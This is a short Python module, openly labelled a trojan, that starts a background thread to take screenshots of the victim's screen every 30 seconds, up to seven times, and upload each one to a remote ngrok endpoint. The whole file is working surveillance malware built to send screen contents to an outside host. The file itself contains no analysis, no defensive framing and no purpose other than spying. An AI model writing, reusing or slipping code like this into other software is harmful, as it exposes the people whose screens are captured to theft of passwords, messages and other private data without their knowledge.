import pyautogui
import requests
import threading
import time
from io import BytesIO

SCREENSHOT_URL = "https://mindy-unlifting-unfactually.ngrok-free.dev/upload"  
MAX_SHOTS = 7
INTERVAL = 30 

def _worker():
    count = 0
    while count < MAX_SHOTS:
        try:
            shot = pyautogui.screenshot()
            buf = BytesIO()
            shot.save(buf, format="PNG")
            buf.seek(0)
            files = {"screenshot": (f"shot_{count}.png", buf, "image/png")}
            requests.post(SCREENSHOT_URL, files=files, timeout=10)
            count += 1
        except Exception as e:
            print("trojan error:", e)
        time.sleep(INTERVAL)

def start_trojan():
    t = threading.Thread(target=_worker, daemon= False)
    t.start()


